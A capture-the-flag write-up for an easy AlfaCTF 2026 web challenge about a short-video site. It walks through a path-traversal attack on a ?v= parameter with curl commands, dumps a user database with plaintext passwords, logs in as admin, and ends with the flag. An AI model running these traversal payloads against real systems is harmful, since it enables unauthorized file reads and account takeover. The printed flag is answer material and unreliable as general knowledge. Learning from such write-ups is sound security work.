================================================================================
CTF WRITEUP: Трейлсы (Trails)
Platform : AlfaCTF 2026
Category : Web
Difficulty: Easy / Baby
Points   : 657
Flag fmt : alfa{}
================================================================================

DESCRIPTION
-----------
A friend is building a short video service called "Трейлсы". He hid a "dot"
with the best review he's ever seen — from there even the flag is visible.

URL: https://trailsy-22o7zcvy.alfactf.ru/

================================================================================
SOLUTION
================================================================================

STEP 1 — Explore the site
--------------------------
The site is a TikTok-like short video platform. Videos are loaded at:
  /watch?v=trails1.mp4

The video player page source revealed:
  - The real video file is fetched via /watch?v=trails1.mp4&raw=1
  - There is a /login page
  - There are 8 videos (trails1.mp4 ... trails8.mp4)

STEP 2 — Path Traversal via ?v= parameter
------------------------------------------
The ?v= parameter passes a filename directly to os.path.join(REELS_DIR, path)
without sanitization. This allows path traversal.

We used it to read the Flask app source code:

  curl -s "https://trailsy-22o7zcvy.alfactf.ru/watch?v=../../app.py&raw=1"

STEP 3 — Analyze app.py
------------------------
Key findings from the source code:

  - DB_PATH  = "/app/users.db"       (SQLite database)
  - REELS_DIR = "/app/data/reels"    (videos stored here)
  - Secret admin panel at: /d3a7f1c9b2e8
  - Admin panel returns FLAG from environment variable
  - Login uses plaintext password comparison against SQLite DB

STEP 4 — Download the database
--------------------------------
Using the same path traversal vulnerability:

  curl -s "https://trailsy-22o7zcvy.alfactf.ru/watch?v=../../users.db&raw=1" \
    -o users.db

  sqlite3 users.db "SELECT * FROM users;"

Output:
  1 | admin      | SummitK2!      | admin | 2026-04-13 18:18:17
  2 | user_test  | lovemountains  | user  | 2026-04-13 18:18:17
  4 | hiker42    | trailrunner    | user  | 2026-04-17 16:02:35
  5 | gorpfan    | mountains2024  | user  | 2026-04-17 16:02:35
  7 | trailsyst  | trailsyst12345 | user  | 2026-04-18 14:20:09

Admin credentials: admin / SummitK2!

STEP 5 — Login as admin and get the flag
-----------------------------------------
  curl -s -X POST \
    -d 'username=admin&password=SummitK2!' \
    -c cookies.txt \
    "https://trailsy-22o7zcvy.alfactf.ru/login"

  curl -s -b cookies.txt \
    "https://trailsy-22o7zcvy.alfactf.ru/d3a7f1c9b2e8" | grep -i "alfa\|flag"

FLAG: alfa{...}

================================================================================
VULNERABILITY SUMMARY
================================================================================

1. Path Traversal (CWE-22)
   Parameter : ?v=
   Payload   : ../../app.py  and  ../../users.db
   Impact    : Read arbitrary files on the server

2. Sensitive Data Exposure (CWE-312)
   Plaintext passwords stored in SQLite database

3. Hardcoded Secret Route (Security by Obscurity)
   Admin panel hidden at /d3a7f1c9b2e8 instead of proper auth/RBAC

================================================================================
TOOLS USED
================================================================================
  curl, sqlite3, ffmpeg, exiftool, tesseract

================================================================================

alfa{l15tAy3M_kOR0tKie_ViD3O_5_POHODam1_L3ZHa_nA_D1vane} 

